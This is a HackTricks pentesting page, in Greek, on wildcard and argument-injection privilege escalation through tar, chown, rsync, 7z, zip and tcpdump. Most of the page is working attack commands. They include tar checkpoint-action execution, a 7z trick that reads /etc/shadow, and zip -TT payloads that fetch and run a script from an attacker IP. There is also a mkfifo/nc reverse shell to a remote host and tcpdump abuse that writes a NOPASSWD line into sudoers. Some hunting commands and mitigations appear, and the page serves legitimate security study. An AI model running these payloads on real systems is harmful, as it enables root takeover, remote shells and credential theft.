# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Κόλπα παράκαμψης με μπαλαντέρ

{{#include ../../banners/hacktricks-training.md}}

> Η **έγχυση ορισμάτων** μέσω wildcard (γνωστή και ως *glob*) συμβαίνει όταν ένα προνομιούχο script εκτελεί ένα δυαδικό αρχείο Unix, όπως τα `tar`, `chown`, `rsync`, `zip`, `7z`, … με ένα wildcard χωρίς εισαγωγικά, όπως το `*`.  
> Επειδή το κέλυφος επεκτείνει το wildcard **πριν** από την εκτέλεση του δυαδικού αρχείου, ένας εισβολέας που μπορεί να δημιουργήσει αρχεία στον κατάλογο εργασίας μπορεί να επιλέξει ονόματα αρχείων που αρχίζουν με `-`, ώστε αυτά να ερμηνευτούν ως **επιλογές αντί για δεδομένα**, παρεισφρέοντας έτσι αυθαίρετες σημαίες ή ακόμη και εντολές.<sup>[[6]](#references)</sup>
> Αυτή η σελίδα συγκεντρώνει χρήσιμες τεχνικές και πρόσφατες έρευνες έως το 2026.

Για τον εντοπισμό προνομιούχων εργασιών, δείτε τις [εργασίες cron και τα χρονόμετρα systemd](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). Για την έκθεση του rsync ειδικά σε δαίμονες, δείτε τη [δοκιμή διείσδυσης rsync](../../network-services-pentesting/873-pentesting-rsync.md).

## chown / chmod

Μπορείτε να **αντιγράψετε τον κάτοχο/την ομάδα ή τα δικαιώματα από ένα αρχείο αναφοράς** εκμεταλλευόμενοι τη σημαία `--reference`, όταν ένα όνομα αρχείου που μοιάζει με επιλογή επεκτείνεται από μπαλαντέρ.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Όταν αργότερα ο root εκτελέσει κάτι όπως:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

Το επεκταμένο `--reference=.drf.php` υπερισχύει του ρητά καθορισμένου κατόχου/τρόπου πρόσβασης, με αποτέλεσμα τα αντίστοιχα αρχεία να κληρονομούν τα μεταδεδομένα από το `.drf.php` (και, με την παραπάνω ρύθμιση, να γίνονται εγγράψιμα από τον εισβολέα).<sup>[[6]](#references)</sup>

Εξετάστε ολόκληρο το προνομιούχο βοηθητικό πρόγραμμα, όχι μόνο τη γραμμή `chown`. Η αλλαγή ιδιοκτησίας μπορεί να αφαιρέσει τα bit set-user-ID ή set-group-ID· το [POSIX αφήνει την περίπτωση με προνόμια απροσδιόριστη από την υλοποίηση](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). Ένα μεταγενέστερο `chmod` στην ίδια εργασία μπορεί να επαναφέρει αυτά τα bit στα αρχεία που είχε επιλέξει νωρίτερα, αλλάζοντας το αποτέλεσμα. Επιβεβαιώστε την πραγματική σειρά εντολών, τον εγγράψιμο κατάλογο του glob, το αρχείο που επηρεάζεται και τη συμπεριφορά των συνδέσμων, τον τελικό κάτοχο και τρόπο πρόσβασης, καθώς και αν το σύστημα αρχείων τηρεί τα bit set-user-ID, προτού το θεωρήσετε διαδρομή εκμετάλλευσης προνομίων. Αν το βοηθητικό πρόγραμμα δεν είναι αναγνώσιμο, αυτά τα βήματα παραμένουν άγνωστα.

*PoC και εργαλείο*: [`wildpwn`](https://github.com/localh0t/wildpwn) (συνδυασμένη επίθεση).<sup>[[7]](#references)</sup>
Δείτε επίσης την κλασική εργασία της DefenseCode για λεπτομέρειες.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` σε προνομιούχο σενάριο

Εξετάστε ένα σενάριο που εκτελείται ως root και αντιγράφει από τον κατάλογο εργασίας που έχει επιλέξει ο καλών, χρησιμοποιώντας ένα απλό glob, όπως το `cp .version * /etc/app/staged/`, όταν ένας χρήστης με λιγότερα προνόμια μπορεί να δημιουργεί εκεί ονόματα αρχείων. Το GNU `cp` μπορεί να ερμηνεύσει ως επιλογή ένα όνομα αρχείου που αρχίζει με παύλα και προκύπτει από την επέκταση του `*`. Η επιλογή `--preserve=mode` μπορεί να διατηρήσει τα bit δικαιωμάτων της πηγής στο νέο αντίγραφο, ενώ η `--target-directory` μπορεί να αλλάξει τον προορισμό της αντιγραφής. Για να επιβεβαιωθεί οποιοδήποτε από αυτά τα αποτελέσματα, πρέπει να επαληθευτούν ο ακριβής κλάδος του σεναρίου, η κατάσταση του προορισμού, τα ενεργά προνόμια, η πολιτική του συστήματος αρχείων και η συμπεριφορά του GNU `cp`· το κείμενο ενός κανόνα sudo ή ενός σεναρίου από μόνο του δεν αποδεικνύει κλιμάκωση προνομίων. Η προσθήκη προθέματος `./` στα τελεστέα ή ο τερματισμός της ανάλυσης επιλογών με `--` αποτρέπει αυτή την ερμηνεία ονομάτων που αρχίζουν με παύλα στο GNU `cp` ([Συχνές ερωτήσεις του GNU Coreutils](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [εγχειρίδιο του `cp`](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Εκτελέστε αυθαίρετες εντολές εκμεταλλευόμενοι τη λειτουργία **checkpoint** του GNU tar και τις ενέργειες checkpoint.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Μόλις ο root εκτελέσει, για παράδειγμα, το `tar -czf /root/backup.tgz *`, εκτελείται ως root το `shell.sh`.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>Παράκαμψη συμπιεστή με bsdtar / macOS: επιφύλαξη

Το προεπιλεγμένο `tar` στις πρόσφατες εκδόσεις του macOS (που βασίζεται στο `libarchive`) *δεν* παρέχει τη διεπαφή `--checkpoint` του GNU tar, αλλά το bsdtar τεκμηριώνει την επιλογή **--use-compress-program** για την επιλογή εξωτερικού συμπιεστή.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Όταν ένα προνομιούχο σκριπτ εκτελεί `tar -cf backup.tar *`, αυτό επιλέγει το `sh` μέσω της `PATH` του θύματος και το bsdtar το εκκινεί ως συμπιεστή.<sup>[[11]](#references)</sup> Αυτό αποδεικνύει την έγχυση επιλογών, αλλά από μόνο του δεν αποτελεί αξιόπιστο μηχανισμό αυθαίρετης εκτέλεσης εντολών: ένα όνομα αρχείου που δημιουργείται από χαρακτήρα μπαλαντέρ δεν μπορεί να περιέχει `/`, και το bsdtar παρέχει δεδομένα αρχειοθήκης αντί για εντολή κελύφους που έχει επιλέξει ο επιτιθέμενος. Η εκτέλεση κώδικα απαιτεί επιπλέον ένα ελεγχόμενο εκτελέσιμο που επιλύεται μέσω της `PATH` ή ένα άλλο κανάλι ορισμάτων μέσω του οποίου μπορεί να προσδιοριστεί ένα χρήσιμο πρόγραμμα.

---

## rsync

Το `rsync` επιτρέπει την παράκαμψη του απομακρυσμένου κελύφους ή του απομακρυσμένου δυαδικού αρχείου μέσω σημαιών γραμμής εντολών, όπως οι `-e` και `--rsync-path`.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Αν αργότερα ο root αρχειοθετήσει τον κατάλογο με `rsync -az * backup:/srv/`, η εγχυμένη σημαία μπορεί να εκτελέσει ένα κέλυφος μέσω του μηχανισμού απομακρυσμένου κελύφους.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (λειτουργία `rsync`).

---

## 7-Zip / 7z / 7za

Ακόμη κι όταν το προνομιούχο σκριπτ προσθέτει *αμυντικά* το πρόθεμα `--` στον χαρακτήρα μπαλαντέρ (για να σταματήσει την ανάλυση επιλογών), το CLI του 7-Zip δέχεται **αρχεία λίστας** αν το όνομα αρχείου έχει ως πρόθεμα το `@`. Αν το συνδυάσετε με συμβολικό σύνδεσμο, μπορείτε να *εξαγάγετε αυθαίρετα αρχεία*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Αν ο root εκτελέσει κάτι όπως:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

Το 7-Zip θα επιχειρήσει να διαβάσει το `root.txt` (→ `/etc/shadow`) ως αρχείο λίστας και θα διακόψει την εκτέλεση, **εμφανίζοντας τα περιεχόμενα στο stderr**.<sup>[[13]](#references)</sup>

Αυτό παρακάμπτει το `-- *`, επειδή το CLI του 7-Zip δέχεται ρητά τόσο κανονικά ονόματα αρχείων όσο και `@listfiles` ως ορίσματα θέσης, οπότε ένα κυριολεκτικό όνομα αρχείου όπως το `@root.txt` εξακολουθεί να αντιμετωπίζεται ειδικά.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Έγχυση ονόματος αρχείου στο Info-ZIP `zip -T`

Υπάρχει ξεχωριστό σημείο ευπάθειας όταν ένα προνομιούχο wrapper **ελέγχει ένα αρχείο με όνομα που επέλεξε ο εισβολέας** με το `zip -T`, ακόμη κι αν το wrapper περνά αυτό το όνομα ως ένα argument σε εισαγωγικά και δεν επεκτείνει ποτέ το `*`. Οι επηρεαζόμενες εκδόσεις του Info-ZIP για Unix ενσωματώνουν τη διαδρομή του αρχείου στην εντολή που χρησιμοποιείται για την εκτέλεση του εργαλείου ελέγχου. Οι μεταχαρακτήρες κελύφους στο **όνομα αρχείου** του αρχείου, όχι σε κάποια καταχώριση του αρχείου ούτε σε επιλογή `-TT` που εισήχθη, μπορούν έτσι να εκτελέσουν εντολές με την ταυτότητα του wrapper.<sup>[[19]](#references)[[20]](#references)</sup>

Ελέγξτε αν έχουν εφαρμοστεί οι διορθώσεις στο εγκατεστημένο πακέτο: το Debian το διόρθωσε στο `zip` 3.0-16, ενώ οι διορθώσεις που έχουν μεταφερθεί από προμηθευτές μπορεί να αντιστοιχούν σε διαφορετική έκδοση. Η έκδοση του `zip` για macOS δεν επηρεαζόταν, σύμφωνα με την αρχική αναφορά.<sup>[[19]](#references)[[21]](#references)</sup>

Σε έναν προσωρινό δοκιμαστικό κατάλογο, σε επηρεαζόμενη έκδοση, αυτή η ακίνδυνη δοκιμή δημιουργεί ένα αρχείο με κυριολεκτικό όνομα που περιέχει σύνταξη κελύφους και, στη συνέχεια, ζητά από το `zip -T` να το ελέγξει. Το αρχείο-δείκτης αποδεικνύει ότι η εντολή του εργαλείου ελέγχου ερμηνεύτηκε από κέλυφος· **δεν** απαιτεί έλεγχο των περιεχομένων του αρχείου πέρα από τη δημιουργία ενός έγκυρου αρχείου.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Ονόματα αρχείων μελών που μοιάζουν με επιλογές

Υπάρχουν δύο ακόμη πρακτικές βασικές τεχνικές όταν μια εφαρμογή περνά ονόματα αρχείων που ελέγχονται από τον χρήστη στο `zip` (είτε μέσω χαρακτήρα μπαλαντέρ είτε απαριθμώντας ονόματα χωρίς `--`). Αυτές απαιτούν τον έλεγχο των ορισμάτων που περνούν ως *μέλη* και όχι της διαδρομής του αρχείου αρχειοθήκης.<sup>[[2]](#references)[[3]](#references)</sup>

- RCE μέσω δοκιμαστικού hook: Το `-T` ενεργοποιεί τη «δοκιμή αρχειοθήκης» και το `-TT <cmd>` αντικαθιστά το πρόγραμμα δοκιμής με ένα αυθαίρετο πρόγραμμα (η πλήρης μορφή είναι: `--unzip-command <cmd>`). Αν μπορείτε να εισαγάγετε ονόματα αρχείων που αρχίζουν με `-`, κατανείμετε τις σημαίες σε διαφορετικά ονόματα αρχείων, ώστε να λειτουργήσει η ανάλυση σύντομων επιλογών.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Σημειώσεις
- ΜΗΝ επιχειρήσετε να χρησιμοποιήσετε ένα μόνο όνομα αρχείου όπως το `'-T -TT <cmd>'` — οι σύντομες επιλογές αναλύονται χαρακτήρα προς χαρακτήρα και αυτό θα αποτύχει. Χρησιμοποιήστε ξεχωριστά διακριτά στοιχεία, όπως φαίνεται.<sup>[[3]](#references)</sup>
- Αν η εφαρμογή αφαιρεί τις κάθετες από τα ονόματα αρχείων, κάντε λήψη από ένα γυμνό όνομα κεντρικού υπολογιστή/IP (προεπιλεγμένη διαδρομή `/index.html`) και αποθηκεύστε τοπικά με `-O`, έπειτα εκτελέστε το.<sup>[[3]](#references)</sup>
- Μπορείτε να εντοπίσετε σφάλματα στην ανάλυση με το `-sc` (εμφάνιση των argv μετά την επεξεργασία) ή το `-h2` (περισσότερη βοήθεια), για να κατανοήσετε πώς καταναλώνονται τα στοιχεία σας.<sup>[[3]](#references)</sup>

Παράδειγμα (τοπική συμπεριφορά στο zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Εξαγωγή/διαρροή δεδομένων: Αν το επίπεδο ιστού εμφανίζει το stdout/stderr του `zip` (συνηθισμένο σε απλοϊκούς wrappers), εγχυμένες σημαίες όπως η `--help` ή σφάλματα από εσφαλμένες επιλογές θα εμφανιστούν στην απόκριση HTTP, επιβεβαιώνοντας την έγχυση στη γραμμή εντολών και διευκολύνοντας τη ρύθμιση του payload.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Πρόσθετοι υποψήφιοι για έγχυση επιλογών

Όταν ένα προνομιούχο wrapper επεκτείνει έναν εγγράψιμο κατάλογο με χαρακτήρα μπαλαντέρ, αξίζει να ελέγξετε αυτά τα τεκμηριωμένα σημεία εισαγωγής επιλογών.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Δυαδικό αρχείο | Σημαία προς εκμετάλλευση | Επίδραση |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Μεταβίβαση μιας συμβολοσειράς εντολής σε ένα κέλυφος |
| `git`   | `-c core.sshCommand=<cmd>` | Χρήση του `<cmd>` αντί του SSH για λήψη/αποστολή μέσω Git |
| `scp`   | `-S <program>` | Χρήση εναλλακτικού προγράμματος σύνδεσης συμβατού με SSH |

Αυτά τα πρωτογενή εργαλεία είναι χρήσιμα για ελέγχους πέρα από τα κλασικά *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Εντοπισμός ευάλωτων wrappers και εργασιών

Πρόσφατες μελέτες περιστατικών και οδηγίες εντοπισμού δείχνουν ότι η έγχυση μέσω wildcard/argv δεν είναι πλέον απλώς πρόβλημα **cron + tar** .<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> Η ίδια κατηγορία σφαλμάτων εξακολουθεί να εμφανίζεται σε:

- λειτουργίες ιστού που «κατεβάζουν τα πάντα ως zip/tar» από καταλόγους μεταφορτώσεων που ελέγχονται από εισβολείς
- κελύφη εντοπισμού σφαλμάτων προμηθευτών/συσκευών που εκθέτουν ένα wrapper του **tcpdump** με πεδία ονόματος αρχείου/φίλτρου που ελέγχονται από εισβολείς
- εργασίες δημιουργίας αντιγράφων ασφαλείας ή εναλλαγής που καλούν τα `tar`, `rsync`, `7z`, `zip`, `chown` ή `chmod` σε εγγράψιμους καταλόγους

Χρήσιμες εντολές αρχικής διαλογής (η κλήση του `pspy` χρησιμοποιεί τις τεκμηριωμένες σημαίες του για συμβάντα διεργασιών/αρχείων και για το διάστημα).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Γρήγοροι εμπειρικοί κανόνες:

- Το `-- *` αποτελεί καλή λύση για πολλά εργαλεία GNU, αλλά **όχι** για τα `7z`/`7za`, επειδή τα `@listfiles` αναλύονται ξεχωριστά.<sup>[[13]](#references)</sup>
- Για το `zip`, αναζητήστε wrappers που απαριθμούν απευθείας ονόματα αρχείων ελεγχόμενα από τον χρήστη· η διάσπαση σύντομων επιλογών (`-T` + `-TT <cmd>`) εξακολουθεί να λειτουργεί ακόμη και χωρίς glob του κελύφους.<sup>[[2]](#references)[[3]](#references)</sup>
- Για το `tcpdump`, δώστε ιδιαίτερη προσοχή σε wrappers που σας επιτρέπουν να ελέγχετε **ονόματα αρχείων εξόδου**, **ρυθμίσεις εναλλαγής** ή ορίσματα **αναπαραγωγής αρχείου καταγραφής** .<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>Σημεία εισαγωγής εναλλαγής του tcpdump (-G/-W/-z): RCE μέσω έγχυσης argv σε wrappers

Όταν ένα περιορισμένο κέλυφος ή wrapper προμηθευτή δημιουργεί μια γραμμή εντολών `tcpdump` συνενώνοντας πεδία που ελέγχονται από τον χρήστη (π.χ. μια παράμετρο «όνομα αρχείου») χωρίς αυστηρή παράθεση/επικύρωση, μπορείτε να εισαγάγετε κρυφά πρόσθετες σημαίες `tcpdump`. Ο συνδυασμός των `-G` (εναλλαγή βάσει χρόνου), `-W` (περιορισμός του αριθμού αρχείων) και `-z <cmd>` (εντολή μετά την εναλλαγή) επιτρέπει την εκτέλεση αυθαίρετων εντολών ως ο χρήστης που εκτελεί το tcpdump (συχνά ως root σε συσκευές).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Μπορείτε να επηρεάσετε το `argv` που μεταβιβάζεται στο `tcpdump` (π.χ. μέσω ενός wrapper όπως το `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- Το wrapper δεν καθαρίζει τα κενά ή τα διακριτικά που αρχίζουν με `-` στο πεδίο ονόματος αρχείου.<sup>[[4]](#references)</sup>

Κλασικό PoC (εκτελεί ένα σενάριο αντίστροφου κελύφους από εγγράψιμη διαδρομή).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- Το `-G 1` περιστρέφει κάθε δευτερόλεπτο και το `-W 1` σταματά μετά από ένα περιστρεφόμενο αρχείο· η καταγραφή πρέπει να λάβει ένα αντίστοιχο πακέτο πριν από την περιστροφή.<sup>[[18]](#references)</sup>
- Το `-z <cmd>` εκτελεί την εντολή μετά την περιστροφή μία φορά για κάθε περιστροφή και περνά τη διαδρομή του κλεισμένου αρχείου αποθήκευσης ως όρισμα· βεβαιωθείτε ότι ο χειρισμός ορισμάτων του σεναρίου/διερμηνευτή συμφωνεί με το payload σας.<sup>[[18]](#references)</sup>

Παραλλαγές χωρίς αφαιρούμενα μέσα:

- Αν διαθέτετε οποιοδήποτε άλλο πρωτόγονο μέσο εγγραφής αρχείων (π.χ. ένα ξεχωριστό περίβλημα εντολών που επιτρέπει ανακατεύθυνση εξόδου), τοποθετήστε το σενάριό σας σε γνωστή διαδρομή και ενεργοποιήστε το `-z /path/script.sh`· αν χρειάζεται, κάντε το σενάριο να καλεί το `/bin/sh` από μόνο του.<sup>[[18]](#references)</sup>
- Αν ένα περίβλημα του προμηθευτή σάς επιτρέπει να επιλέξετε τη διαδρομή περιστροφής, ελέγξτε τον έλεγχο αυτής της διαδρομής μόνο σε συνδυασμό με μια εντολή μετά την περιστροφή που ερμηνεύει το όρισμα του αρχείου αποθήκευσης· ο έλεγχος της διαδρομής από μόνος του δεν εκτελεί τα περιεχόμενα του αρχείου.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: tcpdump με χαρακτήρες μπαλαντέρ/πρόσθετα ορίσματα → αυθαίρετη εγγραφή/ανάγνωση και δικαιώματα root

Παράδειγμα αντενδεικτικού μοτίβου sudoers:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

Ο κανόνας αφήνει διαθέσιμες αρκετές επιλογές σύμφωνα με τον τεκμηριωμένο αναλυτή του tcpdump:<sup>[[3]](#references)[[18]](#references)</sup>
- Το μοτίβο `*` και τα επιτρεπτικά μοτίβα περιορίζουν μόνο το πρώτο όρισμα `-w`. Το `tcpdump` δέχεται πολλαπλές επιλογές `-w`· υπερισχύει η τελευταία.<sup>[[3]](#references)[[18]](#references)</sup>
- Ο κανόνας δεν καθορίζει άλλες επιλογές, επομένως επιτρέπονται οι `-Z`, `-r`, `-V` κ.λπ.<sup>[[3]](#references)[[18]](#references)</sup>

Τα σχετικά πρωτόγονα μέσα τεκμηριώνονται παρακάτω.<sup>[[3]](#references)[[18]](#references)</sup>
- Παράκαμψη της διαδρομής προορισμού με δεύτερο `-w` (το πρώτο απλώς ικανοποιεί το sudoers).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Διάσχιση διαδρομής μέσα στο πρώτο `-w`, για έξοδο από το περιορισμένο δέντρο.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Επιβολή ιδιοκτησίας εξόδου με `-Z root` (δημιουργεί αρχεία ιδιοκτησίας root οπουδήποτε).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Εγγραφή δομημένη ως PCAP μέσω αναπαραγωγής ενός ειδικά διαμορφωμένου capture μέσω `-r`. Η έξοδος του `-w` περιλαμβάνει δυαδικές κεφαλίδες PCAP, επομένως **δεν** αποτελεί γενική δυνατότητα εγγραφής αυθαίρετων ακριβών byte. Ένας καταναλωτής κειμένου, όπως το sudoers, μπορεί παρ’ όλα αυτά να δεχτεί μια μεταγενέστερη γραμμή payload, ακόμη κι αν απορρίψει την κεφαλίδα ως μη έγκυρη σύνταξη· επαληθεύστε τη συμπεριφορά του καταναλωτή προτού βασιστείτε στην εγγραφή.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Αναπαραγωγή PCAP με ενσωματωμένη γραμμή sudoers</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Ανάγνωση αυθαίρετων αρχείων/διαρροή μυστικών με το `-V <file>` (ερμηνεύει μια λίστα αρχείων αποθήκευσης). Τα διαγνωστικά σφάλματος συχνά επαναλαμβάνουν γραμμές, διαρρέοντας περιεχόμενο.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump: έγχυση ορισμάτων Zip για RCE + κλιμάκωση προνομίων λόγω εσφαλμένης ρύθμισης sudo του tcpdump](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - Πλήρης αλυσίδα εκμετάλλευσης](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - Εντοπίστηκε πιθανό κέλυφος μέσω έγχυσης χαρακτήρων μπαλαντέρ](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Επιστροφή στο μέλλον: Οι χαρακτήρες μπαλαντέρ του Unix ανεξέλεγκτοι (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [κλήση του GNU Coreutils `chown`](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [κλήση του GNU Coreutils `chmod`](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [σημεία ελέγχου του GNU tar](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [εγχειρίδιο bsdtar(1)](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [εγχειρίδιο rsync(1)](https://download.samba.org/pub/rsync/rsync.1)
- [13] [σύνταξη γραμμής εντολών του 7-Zip](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [εγχειρίδιο flock(1)](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [εγχειρίδιο του OpenBSD `scp`](https://man.openbsd.org/scp)
- [18] [εγχειρίδιο tcpdump(8)](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - Έγχυση εντολής στην επιλογή test του Info-ZIP](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - Γνωστοποίηση έγχυσης εντολής στην επιλογή test του Info-ZIP](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - Διόρθωση έγχυσης εντολών στο Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
